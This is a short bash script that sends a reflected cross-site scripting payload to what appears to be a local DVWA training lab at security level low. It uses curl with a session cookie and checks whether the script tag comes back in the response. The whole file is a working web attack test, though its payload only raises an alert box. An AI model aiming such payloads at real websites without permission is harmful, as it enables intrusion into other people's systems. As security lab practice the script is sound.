#!/bin/bash

# Raw URL with unencoded payload
XSS_URL="http://192.168.18.104/DVWA/vulnerabilities/xss_r/?name=<script>alert(1)</script>"
COOKIE="security=low; PHPSESSID=h5co2iijt36nhksl22j9het2ko"  # Replace with your real session ID

# Send the reflected XSS payload
RESPONSE=$(curl -s -b "$COOKIE" "$XSS_URL")

# Check if the payload was reflected in the response
if echo "$RESPONSE" | grep -q "<script>alert(1)</script>"; then
    echo "[+] Reflected XSS payload successfully reflected at $(date)"
else
    echo "[-] Reflected XSS attempt sent, but not reflected."
fi
